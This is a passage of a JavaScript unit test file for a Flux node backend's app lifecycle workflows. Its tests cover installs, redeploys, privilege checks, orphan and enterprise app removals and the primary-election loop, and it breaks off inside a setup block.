// Set NODE_CONFIG_DIR before any requires
process.env.NODE_CONFIG_DIR = `${process.cwd()}/tests/unit/globalconfig`;

const { expect } = require('chai');
const operationRegistry = require('../../ZelBack/src/services/utils/operationRegistry');
const mountCheckOwed = require('../../ZelBack/src/services/appMonitoring/mountCheckOwed');
const sinon = require('sinon');
const Dockerode = require('dockerode');
const { performance } = require('perf_hooks');
const { resetGlobalState } = require('./fixtures/globalState');
const { installInFlight } = require('./fixtures/installInFlight');
const axios = require('axios');
const config = require('config');
const advancedWorkflows = require('../../ZelBack/src/services/appLifecycle/advancedWorkflows');
const volumeArchive = require('../../ZelBack/src/services/appSystem/volumeArchive');
const volumeExecutor = require('../../ZelBack/src/services/appSystem/volumeExecutor');
const volumeTopLevel = require('../../ZelBack/src/services/appSystem/volumeTopLevel');
const imageUpdateService = require('../../ZelBack/src/services/imageUpdateService');
const peerIdentityService = require('../../ZelBack/src/services/peerIdentityService');
const { Privilege, authOf } = require('../../ZelBack/src/services/utils/privileges');
const dbHelper = require('../../ZelBack/src/services/dbHelper');
const appsRuntimeState = require('../../ZelBack/src/services/appManagement/appsRuntimeState');
const { InstallOutcome } = require('../../ZelBack/src/services/utils/installOutcome');
const { RemovalOutcome } = require('../../ZelBack/src/services/utils/removalOutcome');
const { MongoNetworkTimeoutError } = require('mongodb');
const log = require('../../ZelBack/src/lib/log');
const https = require('https');
const syncthingService = require('../../ZelBack/src/services/syncthingService');
const appReconciler = require('../../ZelBack/src/services/appMonitoring/appReconciler');
const primaryRole = require('../../ZelBack/src/services/appLifecycle/primaryRole');
const primaryRoleChanges = require('../../ZelBack/src/services/appLifecycle/primaryRoleChanges');
const { appsFolder } = require('../../ZelBack/src/services/utils/appConstants');
const syncthingFolderStateMachine = require('../../ZelBack/src/services/appMonitoring/syncthingFolderStateMachine');
const runnableHere = require('../../ZelBack/src/services/appLifecycle/runnableHere');
const { RECONNECT_GRACE_MS } = require('../../ZelBack/src/services/appMonitoring/peerFolderLiveness');
const { PeerComponent } = require('../../ZelBack/src/services/appMonitoring/peerComponent');
const fluxEventBus = require('../../ZelBack/src/services/utils/fluxEventBus');
const { addressMoveEvents, EVENTS: ADDRESS_MOVE_EVENTS } = require('../../ZelBack/src/services/utils/addressMoveEvents');
const appInstaller = require('../../ZelBack/src/services/appLifecycle/appInstaller');
const unrunnableSpecifications = require('../../ZelBack/src/services/appLifecycle/unrunnableSpecifications');
const hwRequirements = require('../../ZelBack/src/services/appRequirements/hwRequirements');
const handbackTurns = require('../../ZelBack/src/services/utils/handbackTurns');
const networkStateService = require('../../ZelBack/src/services/networkStateService');
const appPlacements = require('../../ZelBack/src/services/appManagement/appPlacements');
const appRebuild = require('../../ZelBack/src/services/appLifecycle/appRebuild');
const appNetworkLinker = require('../../ZelBack/src/services/appLifecycle/appNetworkLinker');
const registryManager = require('../../ZelBack/src/services/appDatabase/registryManager');
const appControllerModule = require('../../ZelBack/src/services/appManagement/appController');
const appInspector = require('../../ZelBack/src/services/appManagement/appInspector');
const volumeService = require('../../ZelBack/src/services/utils/volumeService');
const volumeTurn = require('../../ZelBack/src/services/utils/volumeTurn');
const dockerServiceModule = require('../../ZelBack/src/services/dockerService');
const serviceHelper = require('../../ZelBack/src/services/serviceHelper');
const fluxNetworkHelper = require('../../ZelBack/src/services/fluxNetworkHelper');
const daemonServiceUtils = require('../../ZelBack/src/services/daemonService/daemonServiceUtils');
const appQueryService = require('../../ZelBack/src/services/appQuery/appQueryService');
const appUninstaller = require('../../ZelBack/src/services/appLifecycle/appUninstaller');
const appSwapPoolService = require('../../ZelBack/src/services/appLifecycle/appSwapPoolService');
const fluxCaching = require('../../ZelBack/src/services/utils/cacheManager');

// The operator stop lock as appsRuntimeState.operatorStopState answers it.
const UNLOCKED = { stopped: false, startRequested: false, force: false };
const LOCKED = { stopped: true, startRequested: false, force: false };
const START_REQUESTED = { stopped: true, startRequested: true, force: false };
const START_REQUESTED_AS_PRIMARY = { ...START_REQUESTED, asPrimary: true };

// The block a give-up pass runs on, and the production period between passes.
// A pass on a multiple of its period, judged at its due block's time and the
// time of the pass before it.
const GIVE_UP_PASS = {
  height: 3000008, period: 44, time: 1700000000, previousTime: 1700000000 - 1320,
};

describe('advancedWorkflows tests', () => {
  // The election waits for a current app database.
  beforeEach(() => {
    const state = require('../../ZelBack/src/services/utils/globalState'); // eslint-disable-line global-require
    state.localDatabase.open('test');
    state.appDatabase.open('test');
  });

  // Docker as a node with no app containers answers, for every path a test
  // does not stub itself.
  beforeEach(() => {
    sinon.stub(Dockerode.prototype, 'listContainers').resolves([]);
    // nothing holds any component's data, unless a test says something does
    sinon.stub(appsRuntimeState, 'isRestoreUnfinished').resolves(false);
    sinon.stub(appsRuntimeState, 'forgetRepair').resolves();
    sinon.stub(appsRuntimeState, 'dataHold').resolves(null);
    sinon.stub(appsRuntimeState, 'releaseDataHold').resolves(null);
    // the node has room for every app, unless a test says it does not
    sinon.stub(hwRequirements, 'admitApp').resolves();
  });

  afterEach(() => {
    sinon.restore();
  });

  describe('softInstallComponent', () => {
    // eslint-disable-next-line global-require
    const globalState = require('../../ZelBack/src/services/utils/globalState');
    // eslint-disable-next-line global-require
    const generalService = require('../../ZelBack/src/services/generalService');

    const component = () => ({ name: 'web', containerData: '/data', cpu: 0.5, ram: 500, hdd: 5 });
    const appSpec = () => ({ name: 'testapp', version: 4, compose: [component()] });
    const makeRes = () => ({ write: sinon.stub(), flush: sinon.stub() });

    it('declines when the tier lookup answers nothing', async () => {
      sinon.stub(generalService, 'nodeTier').resolves(undefined);

      const result = await advancedWorkflows.softInstallComponent(appSpec(), component(), makeRes());

      expect(result).to.equal(InstallOutcome.DECLINED);
    });

    it('declines when the tier lookup throws', async () => {
      sinon.stub(generalService, 'nodeTier').rejects(new Error('benchmark unreachable'));

      const result = await advancedWorkflows.softInstallComponent(appSpec(), component(), makeRes());

      expect(result).to.equal(InstallOutcome.DECLINED);
    });

    it('stops, removing nothing, when the database does not answer', async () => {
      sinon.stub(generalService, 'nodeTier').resolves('cumulus');
      sinon.stub(appInstaller, 'installApplicationSoft').rejects(new MongoNetworkTimeoutError('connection timed out'));
      const removeAppLocally = sinon.stub(appUninstaller, 'removeAppLocally').resolves();

      const result = await advancedWorkflows.softInstallComponent(appSpec(), component(), makeRes());

      expect(result).to.equal(InstallOutcome.DEFERRED);
      sinon.assert.notCalled(removeAppLocally);
    });

    it('leaves the app installed when the component does not come back, and asks the reconciler to recreate it', async () => {
      sinon.stub(generalService, 'nodeTier').resolves('cumulus');
      sinon.stub(appInstaller, 'installApplicationSoft').rejects(new Error('Error pulling image'));
      const removeAppLocally = sinon.stub(appUninstaller, 'removeAppLocally').resolves();
      const enqueue = sinon.stub(appReconciler, 'enqueue');

      const result = await advancedWorkflows.softInstallComponent(appSpec(), component(), makeRes());

      expect(result).to.equal(InstallOutcome.FAILED);
      sinon.assert.notCalled(removeAppLocally);
      sinon.assert.calledOnceWithExactly(enqueue, 'web_testapp');
    });

    it('leaves an install a removal stopped to that removal, removing nothing', async () => {
      sinon.stub(generalService, 'nodeTier').resolves('cumulus');
      sinon.stub(appInstaller, 'installApplicationSoft').rejects(new operationRegistry.OperationPreemptedError('testapp', 'removal'));
      const removeAppLocally = sinon.stub(appUninstaller, 'removeAppLocally').resolves();

      let thrown = null;
      await advancedWorkflows.softInstallComponent(appSpec(), component(), makeRes()).catch((error) => { thrown = error; });

      expect(thrown).to.be.instanceOf(operationRegistry.OperationPreemptedError);
      sinon.assert.notCalled(removeAppLocally);
    });

    it('installs beside another app\'s install, and leaves that install holding its app', async () => {
      const other = operationRegistry.acquire('otherapp', 'install', 'test');
      sinon.stub(generalService, 'nodeTier').resolves('cumulus');
      sinon.stub(appInstaller, 'installApplicationSoft').resolves();

      const result = await advancedWorkflows.softInstallComponent(appSpec(), component(), makeRes());

      expect(result, 'refused for another app\'s install').to.equal(InstallOutcome.INSTALLED);
      expect(operationRegistry.get('otherapp'), 'this install released the other install\'s app').to.deep.include({ type: 'install' });
      operationRegistry.release('otherapp', other);
    });

    [[true, 'Flux App component web_testapp successfully installed and launched'],
      [false, 'Flux App component web_testapp successfully installed"']].forEach(([started, closing]) => {
      it(`closes with "${closing.replace('"', '')}" when its container ${started ? 'was' : 'was not'} started here`, async () => {
        sinon.stub(generalService, 'nodeTier').resolves('cumulus');
        sinon.stub(appInstaller, 'installApplicationSoft').resolves(started);
        const res = makeRes();

        await advancedWorkflows.softInstallComponent(appSpec(), component(), res);

        expect(res.write.args.map(([chunk]) => String(chunk)).join('\n')).to.include(closing);
      });
    });

    it('declines, touching nothing, an app the node has no room for', async () => {
      sinon.stub(generalService, 'nodeTier').resolves('cumulus');
      hwRequirements.admitApp.rejects(new Error('Insufficient RAM on Flux Node to spawn an application'));
      const installSoft = sinon.stub(appInstaller, 'installApplicationSoft').resolves();

      const result = await advancedWorkflows.softInstallComponent(appSpec(), component(), makeRes());

      expect(result).to.equal(InstallOutcome.DECLINED);
      sinon.assert.notCalled(installSoft);
    });

    it('refuses an app whose removal is pending', async () => {
      const nodeTier = sinon.stub(generalService, 'nodeTier').resolves('cumulus');
      globalState.departingApps.enter('testapp');
      try {
        const result = await advancedWorkflows.softInstallComponent(appSpec(), component(), makeRes());

        expect(result).to.equal(InstallOutcome.BUSY);
        expect(nodeTier.called, 'the refusal is decided before any work is done').to.be.false;
      } finally {
        globalState.departingApps.leave('testapp');
      }
    });
  });

  describe('redeployComponentAPI tests', () => {
    let req;
    let res;
    let globalState;
    let verificationHelper;

    beforeEach(() => {
      // eslint-disable-next-line global-require
      globalState = require('../../ZelBack/src/services/utils/globalState');
      globalState.restoreInProgress = [];

      // eslint-disable-next-line global-require
      verificationHelper = require('../../ZelBack/src/services/verificationHelper');

      req = {
        params: {},
        query: {},
        headers: {},
      };
      res = {
        json: sinon.stub(),
        write: sinon.stub(),
        flush: sinon.stub(),
        end: sinon.stub(),
        setHeader: sinon.stub(),
        writableEnded: false,
      };
    });

    it('should return error if appname is not provided', async () => {
      req.params.component = 'frontend';

      await advancedWorkflows.redeployComponentAPI(req, res);

      expect(res.json.calledOnce).to.be.true;
      const response = res.json.firstCall.args[0];
      expect(response.status).to.equal('error');
      expect(response.data.message).to.include('No Flux App specified');
    });

    it('should return error if component is not provided', async () => {
      req.params.appname = 'myapp';

      await advancedWorkflows.redeployComponentAPI(req, res);

      expect(res.json.calledOnce).to.be.true;
      const response = res.json.firstCall.args[0];
      expect(response.status).to.equal('error');
      expect(response.data.message).to.include('No component specified');
    });

    it('should return error if appname contains underscore', async () => {
      req.params.appname = 'frontend_myapp';
      req.params.component = 'frontend';

      await advancedWorkflows.redeployComponentAPI(req, res);

      expect(res.json.calledOnce).to.be.true;
      const response = res.json.firstCall.args[0];
      expect(response.status).to.equal('error');
      expect(response.data.message).to.include('Invalid app name format');
    });

    it('waits for a restore of the app to end before it redeploys', async () => {
      req.params.appname = 'myapp';
      req.params.component = 'frontend';
      const token = operationRegistry.acquire('myapp', 'restore', 'test');
      sinon.stub(verificationHelper, 'verifyPrivilege').resolves(true);
      let done = false;

      const redeploying = advancedWorkflows.redeployComponentAPI(req, res).then(() => { done = true; });
      // eslint-disable-next-line no-await-in-loop
      while (!done && !res.write.called) await new Promise((resolve) => { setImmediate(resolve); });
      await new Promise((resolve) => { setImmediate(resolve); });

      expect(done).to.equal(false);
      expect(res.write.firstCall.args[0]).to.include('Waiting for the restore of myapp to finish before redeploying');
      operationRegistry.release('myapp', token);
      await redeploying;
      expect(operationRegistry.isHeld('myapp')).to.equal(false);
    });

    // The gate IS the policy: appownerorfluxteam refuses the node operator, and a
    // forced redeploy rm -rf's the component's volume, so admitting them here
    // would be the way around the appremove gate that already refuses them.
    it('gates a component redeploy on the privilege that refuses the node operator', async () => {
      req.params.appname = 'myapp';
      req.params.component = 'frontend';

      sinon.stub(verificationHelper, 'verifyPrivilege').resolves(false);

      await advancedWorkflows.redeployComponentAPI(req, res);

      expect(res.json.calledOnce).to.be.true;
      sinon.assert.calledOnceWithExactly(verificationHelper.verifyPrivilege, Privilege.APP_OWNER_OR_FLUX_TEAM, authOf(req), { appName: 'myapp' });
    });

    it('should handle force parameter from query string', async () => {
      req.params.appname = 'myapp';
      req.params.component = 'frontend';
      req.query.force = 'true';

      sinon.stub(verificationHelper, 'verifyPrivilege').resolves(true);
      sinon.stub(dbHelper, 'databaseConnection').returns({
        db: () => ({}),
      });
      sinon.stub(dbHelper, 'findOneInDatabase').resolves(null);

      await advancedWorkflows.redeployComponentAPI(req, res);

      // Should attempt to call hardRedeployComponent but will fail because app not found
      expect(res.json.calledOnce).to.be.true;
    });
  });

  // The whole-app gate matters for the same reason the component one does, and
  // for more of the app: force=true takes every component through a hard
  // uninstall, so all of the app's data on this node goes with it.
  describe('redeployAPI tests', () => {
    let req;
    let res;
    let globalState;
    let verificationHelper;

    beforeEach(() => {
      // eslint-disable-next-line global-require
      globalState = require('../../ZelBack/src/services/utils/globalState');
      globalState.restoreInProgress = [];

      // eslint-disable-next-line global-require
      verificationHelper = require('../../ZelBack/src/services/verificationHelper');

      req = { params: {}, query: {}, headers: {} };
      res = {
        json: sinon.stub(),
        write: sinon.stub(),
        flush: sinon.stub(),
        end: sinon.stub(),
        setHeader: sinon.stub(),
        writableEnded: false,
      };
    });

    it('gates a redeploy on the privilege that refuses the node operator', async () => {
      req.params.appname = 'myapp';

      sinon.stub(verificationHelper, 'verifyPrivilege').resolves(false);

      await advancedWorkflows.redeployAPI(req, res);

      expect(res.json.calledOnce).to.be.true;
      sinon.assert.calledOnceWithExactly(verificationHelper.verifyPrivilege, Privilege.APP_OWNER_OR_FLUX_TEAM, authOf(req), { appName: 'myapp' });
    });

    it('hands a global redeploy its share for this node, which runs in process', async () => {
      req.params = { appname: 'myapp', force: 'true', global: 'true' };
      sinon.stub(verificationHelper, 'verifyPrivilege').resolves(true);
      const globalCommand = sinon.stub(appControllerModule, 'executeAppGlobalCommand').resolves();

      await advancedWorkflows.redeployAPI(req, res);

      sinon.assert.calledOnceWithExactly(globalCommand, 'myapp', 'redeploy', authOf(req), true, advancedWorkflows.redeployHere);
    });

    it('refuses the local share of a redeploy for an app this node does not hold', async () => {
      sinon.stub(dbHelper, 'databaseConnection').returns({ db: () => ({}) });
      sinon.stub(dbHelper, 'findOneInDatabase').resolves(null);

      let thrown;
      try {
        await advancedWorkflows.redeployHere('myapp', false);
      } catch (error) {
        thrown = error;
      }

      expect(thrown.message).to.equal('Flux App myapp is not installed on this node');
    });
  });

  describe('forceAppRemovals', () => {
    let remove;

    beforeEach(() => {
      resetGlobalState();
      sinon.stub(fluxNetworkHelper, 'getLocalSocketAddress').resolves('203.0.113.60:16127');
      sinon.stub(appQueryService, 'listAllApps').resolves({ status: 'success', data: [{ Names: ['/fluxweb_orphanapp'] }] });
      sinon.stub(appQueryService, 'installedApps').resolves({ status: 'success', data: [] });
      sinon.stub(dbHelper, 'databaseConnection').returns({ db: () => ({}) });
      sinon.stub(registryManager, 'getApplicationGlobalSpecifications').resolves({ name: 'orphanapp' });
      sinon.stub(serviceHelper, 'delay').resolves();
      remove = sinon.stub(appUninstaller, 'removeAppLocally').resolves();
    });

    afterEach(() => sinon.restore());

    it('broadcasts the removal of an orphan whose location cannot be read', async () => {
      sinon.stub(dbHelper, 'findOneInDatabase').rejects(new MongoNetworkTimeoutError('timed out'));

      await advancedWorkflows.forceAppRemovals();

      sinon.assert.calledOnceWithExactly(remove, 'orphanapp', null, true, true, true);
    });

    it('does not broadcast the removal of an orphan this node is not listed for', async () => {
      sinon.stub(dbHelper, 'findOneInDatabase').resolves(null);

      await advancedWorkflows.forceAppRemovals();

      sinon.assert.calledOnceWithExactly(remove, 'orphanapp', null, true, true, false);
    });

    it('removes an orphan while another app is being installed', async () => {
      sinon.stub(dbHelper, 'findOneInDatabase').resolves(null);
      const install = await installInFlight('otherapp');

      await advancedWorkflows.forceAppRemovals();
      await install.finish();

      sinon.assert.calledOnceWithExactly(remove, 'orphanapp', null, true, true, false);
    });

    it('removes nothing when the installed apps cannot be read', async () => {
      appQueryService.installedApps.resolves({ status: 'error', data: { message: 'timed out' } });
      sinon.stub(dbHelper, 'findOneInDatabase').resolves(null);
      const warned = sinon.stub(log, 'warn');

      await advancedWorkflows.forceAppRemovals();

      sinon.assert.notCalled(remove);
      sinon.assert.calledWithMatch(warned, /Unable to read the apps docker runs and the installed apps/);
    });

    it('removes nothing when the apps docker runs cannot be read', async () => {
      appQueryService.listAllApps.resolves({ status: 'error', data: { message: 'docker did not answer' } });
      sinon.stub(dbHelper, 'findOneInDatabase').resolves(null);
      const warned = sinon.stub(log, 'warn');

      await advancedWorkflows.forceAppRemovals();

      sinon.assert.notCalled(remove);
      sinon.assert.calledWithMatch(warned, /Unable to read the apps docker runs and the installed apps/);
    });
  });

  describe('checkAndRemoveEnterpriseAppsOnNonArcane', () => {
    afterEach(() => sinon.restore());

    // Removals of different apps run at once: each app has its own manager.
    it('sends every removal before any of them ends', async () => {
      sinon.stub(dbHelper, 'databaseConnection').returns({ db: () => ({}) });
      sinon.stub(dbHelper, 'findInDatabase').resolves([
        {
          name: 'enta', version: 8, enterprise: 'blob', compose: [{ name: 'web' }],
        },
        {
          name: 'entb', version: 8, enterprise: 'blob', compose: [{ name: 'web' }],
        },
      ]);
      sinon.stub(dbHelper, 'findOneInDatabase').callsFake(async (_db, _collection, query) => ({ name: query.name, version: 8, enterprise: 'blob' }));
      const ends = Promise.withResolvers();
      const remove = sinon.stub(appUninstaller, 'removeAppLocally').callsFake(() => ends.promise);

      const check = advancedWorkflows.checkAndRemoveEnterpriseAppsOnNonArcane();
      await new Promise((resolve) => { setTimeout(resolve, 10); });

      expect(remove.getCalls().map((call) => call.args[0])).to.deep.equal(['enta', 'entb']);
      ends.resolve('removed');
      await check;
    });

    it('keeps an app installed at a readable specification whose registered one is enterprise', async () => {
      sinon.stub(dbHelper, 'databaseConnection').returns({ db: () => ({}) });
      sinon.stub(dbHelper, 'findInDatabase').resolves([
        { name: 'plain', version: 8, compose: [{ name: 'web' }] },
        {
          name: 'sealed', version: 8, enterprise: 'blob', compose: [{ name: 'web' }],
        },
      ]);
      sinon.stub(dbHelper, 'findOneInDatabase').callsFake(async (_db, _collection, query) => ({ name: query.name, version: 8, enterprise: 'blob' }));
      const remove = sinon.stub(appUninstaller, 'removeAppLocally').resolves('removed');

      await advancedWorkflows.checkAndRemoveEnterpriseAppsOnNonArcane();

      expect(remove.getCalls().map((call) => call.args[0])).to.deep.equal(['sealed']);
    });

    it('runs again once the registry it could not read answers, and not after', async () => {
      const clock = sinon.useFakeTimers({ toFake: ['setTimeout'] });
      sinon.stub(dbHelper, 'databaseConnection').returns({ db: () => ({}) });
      sinon.stub(dbHelper, 'findInDatabase').resolves([{ name: 'enterpriseCandidate' }]);
      const registryRead = sinon.stub(dbHelper, 'findOneInDatabase');
      registryRead.onFirstCall().rejects(new MongoNetworkTimeoutError('timed out'));
      registryRead.resolves({ name: 'enterpriseCandidate', version: 7 });

      await advancedWorkflows.checkAndRemoveEnterpriseAppsOnNonArcane();
      sinon.assert.calledOnce(registryRead);

      await clock.tickAsync(5 * 60 * 1000);
      sinon.assert.calledTwice(registryRead);

      await clock.tickAsync(60 * 60 * 1000);
      sinon.assert.calledTwice(registryRead);
    });
  });

  // A component redeploy rebuilds the component as the app is installed, and has its
  // image on the node before the component comes down.
  const componentOf = (name, repotag = `myapp/${name}:1.0`) => ({
    name,
    description: `${name} component`,
    repotag,
    ports: [],
    domains: [],
    environmentParameters: [],
    commands: [],
    containerPorts: [],
    containerData: '/data',
    cpu: 0.1,
    ram: 100,
    hdd: 1,
    tiered: false,
  });
  const composedRow = (compose) => ({
    version: 4, name: 'myapp', description: 'my app', owner: '1CbErtneaX2QVyUfwU7JGB7VzvPgrgc3uC', instances: 3, compose,
  });
  const v3Row = {
    version: 3,
    name: 'myapp',
    description: 'my app',
    owner: '1CbErtneaX2QVyUfwU7JGB7VzvPgrgc3uC',
    repotag: 'nginx:latest',
    ports: ['31000'],
    domains: [''],
    enviromentParameters: [],
    commands: [],
    containerPorts: ['80'],
    containerData: '/data',
    cpu: 0.5,
    ram: 500,
    hdd: 5,
    tiered: false,
    instances: 3,
  };
  // The installed row from the local database, `listed` from the registry.
  function stubRows(installed, listed = installed) {
    sinon.stub(dbHelper, 'databaseConnection').returns({ db: (name) => ({ name }) });
    sinon.stub(dbHelper, 'findOneInDatabase').callsFake(async (database) => (database.name === config.database.appslocal.database ? installed : listed));
  }

  // eslint-disable-next-line no-restricted-syntax
  for (const kind of ['soft', 'hard']) {
    const redeploy = (res) => (kind === 'soft'
      ? advancedWorkflows.softRedeployComponent('myapp', 'frontend', res)
      : advancedWorkflows.hardRedeployComponent('myapp', 'frontend', res));
    const teardownName = kind === 'soft' ? 'softUninstallComponent' : 'hardUninstallComponent';

    describe(`${kind}RedeployComponent tests`, () => {
      let globalState;
      let res;

      beforeEach(() => {
        // the redeploy owes a component it takes down a new volume
        sinon.stub(appsRuntimeState, 'setVolumeOwed').resolves();
        // eslint-disable-next-line global-require
        globalState = require('../../ZelBack/src/services/utils/globalState');
        resetGlobalState();
        // A node past its acquisition window, which is what every redeploy below is
        // about. mayTearDownToRebuild declines while the gate is shut, and afterEach
        // closes it again.
        globalState.policyReady = true;
        res = { write: sinon.stub(), flush: sinon.stub() };
      });

      // Reset on the way out as well as in. This is module state shared with every
      // describe that follows, and a suite that only resets on the way in leaves
      // whatever its last test set standing for the rest of the file.
      afterEach(() => {
        resetGlobalState();
        sinon.restore();
      });

      it('refuses a component of an app this node does not hold', async () => {
        stubRows(null);

        const error = await redeploy(res).catch((caught) => caught);

        expect(error.message).to.equal('Flux App myapp is not installed on this node');
      });

      it('refuses a component of an app with no components', async () => {
        stubRows(v3Row);

        const error = await redeploy(res).catch((caught) => caught);

        expect(error.message).to.include('is not a composed application');
      });

      it('refuses a component the app does not have', async () => {
        stubRows(composedRow([componentOf('backend')]));

        const error = await redeploy(res).catch((caught) => caught);

        expect(error.message).to.include('Component frontend not found');
      });

      // The app's own row still holds the specification being replaced while the
      // component is reinstalled: counting it would ask the node for room for both.
      it('checks the specification without counting the app it replaces', async () => {
        stubRows(composedRow([componentOf('frontend')]));
        const teardown = sinon.stub(appUninstaller, teardownName).resolves();
        sinon.stub(serviceHelper, 'delay').resolves();
        const checkAppRequirements = sinon.stub(appInstaller, 'checkAppRequirements').rejects(new Error('stop here'));

        const error = await redeploy(res).catch((caught) => caught);

        expect(error.message).to.equal('stop here');
        expect(checkAppRequirements.firstCall.args[4]).to.deep.equal({ replacing: 'myapp' });
        sinon.assert.notCalled(teardown);
      });

      it('rebuilds the component as the app is installed, not as a newer specification lists it', async () => {
        stubRows(composedRow([componentOf('frontend', 'myapp/frontend:1.0')]), composedRow([componentOf('frontend', 'myapp/frontend:2.0')]));
        sinon.stub(appInstaller, 'checkAppRequirements').resolves(true);
        const pull = sinon.stub(appInstaller, 'verifyAndPullImage').rejects(new Error('stop here'));

        await redeploy(res).catch(() => {});

        sinon.assert.calledWithMatch(pull, { name: 'frontend', repotag: 'myapp/frontend:1.0' });
      });

      it('leaves the component running when its image cannot be had', async () => {
        stubRows(composedRow([componentOf('frontend')]));
        sinon.stub(appInstaller, 'checkAppRequirements').resolves(true);
        sinon.stub(appInstaller, 'verifyAndPullImage').rejects(new Error('pull access denied'));
        const teardown = sinon.stub(appUninstaller, teardownName).resolves();
        const enqueue = sinon.stub(appReconciler, 'enqueue');

        const error = await redeploy(res).catch((caught) => caught);

        expect(error.message).to.equal('pull access denied');
        sinon.assert.notCalled(teardown);
        sinon.assert.notCalled(enqueue);
      });

      it('has the image on the node before the component comes down, and does not pull it again', async () => {
        stubRows(composedRow([componentOf('frontend')]));
        sinon.stub(appInstaller, 'checkAppRequirements').resolves(true);
        const pull = sinon.stub(appInstaller, 'verifyAndPullImage').resolves();
        const teardown = sinon.stub(appUninstaller, teardownName).resolves();
        sinon.stub(serviceHelper, 'delay').resolves();
        // eslint-disable-next-line global-require
        sinon.stub(require('../../ZelBack/src/services/upnpd'), 'upnpKnown').returns(true);
        const install = kind === 'soft'
          ? sinon.stub(appInstaller, 'installApplicationSoft').resolves(true)
          : sinon.stub(appInstaller, 'registerAppLocally').resolves(InstallOutcome.INSTALLED);
        if (kind === 'soft') {
          // eslint-disable-next-line global-require
          sinon.stub(require('../../ZelBack/src/services/generalService'), 'nodeTier').resolves('cumulus');
        }

        await redeploy(res);

        sinon.assert.calledOnce(pull);
        sinon.assert.callOrder(pull, teardown, install);
        const options = kind === 'soft' ? install.firstCall.args[5] : install.firstCall.args[4];
        expect(options.imagePulled, 'the reinstall pulls the image again').to.equal(true);
      });

      if (kind === 'soft') {
        it('answers the database error, not "not installed", when the row cannot be read', async () => {
          sinon.stub(dbHelper, 'databaseConnection').returns({ db: () => ({}) });
          sinon.stub(dbHelper, 'findOneInDatabase').rejects(new MongoNetworkTimeoutError('timed out'));

          const error = await redeploy(res).catch((caught) => caught);

          expect(error).to.be.instanceOf(MongoNetworkTimeoutError);
        });

        it('waits for a backup of the app to end before it runs, and releases the app after', async () => {
          const token = operationRegistry.acquire('myapp', 'backup', 'test');
          // the redeploy's first read fails, so the test sees when it ran
          sinon.stub(dbHelper, 'databaseConnection').returns({ db: () => ({}) });
          const read = sinon.stub(dbHelper, 'findOneInDatabase').rejects(new MongoNetworkTimeoutError('timed out'));
          const redeploying = redeploy(res).catch((caught) => caught);

          await new Promise((resolve) => { setImmediate(resolve); });
          expect(read.called, 'ran while the backup held the app').to.equal(false);
          expect(res.write.firstCall.args[0]).to.include('Waiting for the backup of myapp to finish before redeploying');
          operationRegistry.release('myapp', token);

          expect(await redeploying).to.be.instanceOf(MongoNetworkTimeoutError);
          expect(operationRegistry.isHeld('myapp')).to.equal(false);
        });

        it('redeploys a component whatever another app\'s install, removal or redeploy is doing', async () => {
          operationRegistry.acquire('installingapp', 'install', 'test');
          operationRegistry.acquire('removingapp', 'remove', 'test');
          operationRegistry.acquire('redeployingapp', 'redeploy', 'test');
          sinon.stub(dbHelper, 'databaseConnection').returns({ db: () => ({}) });
          const read = sinon.stub(dbHelper, 'findOneInDatabase').rejects(new MongoNetworkTimeoutError('timed out'));

          await redeploy(res).catch(() => {});

          expect(read.called, 'refused for another app\'s operation').to.equal(true);
        });

        it('refuses a redeploy whose caller does not wait while another operation holds the app', async () => {
          const token = operationRegistry.acquire('myapp', 'backup', 'test');

          const ran = await advancedWorkflows.softRedeploy('myapp', res, { wait: false });

          expect(ran).to.equal(false);
          expect(res.write.lastCall.args[0]).to.include('Refused: a backup of myapp is in progress');
          operationRegistry.release('myapp', token);
        });
      }
    });
  }

  describe('startMasterSlaveApps tests', () => {
    const intervalMs = config.fluxapps.masterSlaveIntervalMs;
    // A pass on a node that is shutting down returns at the top, so each one is a
    // single count of masterSlave:cycles and nothing else.
    const shuttingDownNode = () => ({ shutdownInProgress: true });
    const noApps = () => sinon.stub().resolves({ status: 'success', data: [] });
    let clock;
    let cycles;
    let loop;

    beforeEach(() => {
      clock = sinon.useFakeTimers({ toFake: ['setTimeout', 'clearTimeout'] });
      cycles = sinon.spy(fluxEventBus, 'count').withArgs('masterSlave:cycles');
    });

    afterEach(() => {
      loop?.stop();
      loop = null;
    });

    it('runs a pass at once, and the next one the interval after it ends', async () => {
      loop = advancedWorkflows.startMasterSlaveApps(shuttingDownNode(), noApps(), noApps(), https);
      await clock.tickAsync(0);
      expect(cycles.callCount).to.equal(1);

      await clock.tickAsync(intervalMs - 1);
      expect(cycles.callCount).to.equal(1);
      await clock.tickAsync(1);
      expect(cycles.callCount).to.equal(2);
      await clock.tickAsync(intervalMs);
      expect(cycles.callCount).to.equal(3);
    });

    it('runs no further pass once stopped', async () => {
      loop = advancedWorkflows.startMasterSlaveApps(shuttingDownNode(), noApps(), noApps(), https);
      await clock.tickAsync(0);
      loop.stop();

      await clock.tickAsync(intervalMs * 3);
      expect(cycles.callCount).to.equal(1);
    });

    it('keeps running passes after one throws', async () => {
      fluxEventBus.count.restore();
      const count = sinon.stub(fluxEventBus, 'count');
      count.withArgs('masterSlave:cycles').onFirstCall().throws(new Error('count failed'));
      const logError = sinon.stub(log, 'error');

      loop = advancedWorkflows.startMasterSlaveApps(shuttingDownNode(), noApps(), noApps(), https);
      await clock.tickAsync(0);
      expect(logError.calledWithMatch('count failed'), 'the first pass never threw, so this proves nothing').to.equal(true);

      await clock.tickAsync(intervalMs);
      expect(count.withArgs('masterSlave:cycles').callCount).to.equal(2);
    });
  });

  describe('masterSlaveApps tests', () => {
    let globalState;
    let serviceHelperStub;
    let serviceHelperDelayStub;
    let fluxNetworkHelperStub;
    let registryManagerStub;
    let primaryAddressStub;
    let ownAddressStub;
    let shuttingDownNodesStub;
    let dockerServiceStub;
    let syncthingServiceStub;
    let syncthingCompletionStub;
    let syncthingDeviceStatsStub;
    let syncthingStatusStub;
    let syncthingDevicesStub;
    let axiosGetStub;
    let dockerActualStub;

    // The election reads a component it holds no intent for through
    // appReconciler.dockerActual: these are the ones docker reports running.
    // Returns the set, so a test can stop one through the reconciler.
    const dockerRunning = (identifiers) => {
      const up = new Set(identifiers);
      dockerActualStub.callsFake(async (identifier) => ({
        reachable: true, indeterminate: false, exists: true, running: up.has(identifier),
      }));
      return up;
    };

    // What FDM sends when it IS answering and this app simply has no primary
    // yet: a success body carrying an empty ips array. test-infra/fdm-stub
    // returns exactly this, and it is a different fact from FDM not answering
    // at all - that arrives as a rejection and stands the election down.
    // A factory, not a shared literal, so no test can leak a mutation forward.
    const fdmNoPrimary = () => ({ data: { status: 'success', data: { ips: [] } } });

    beforeEach(() => {
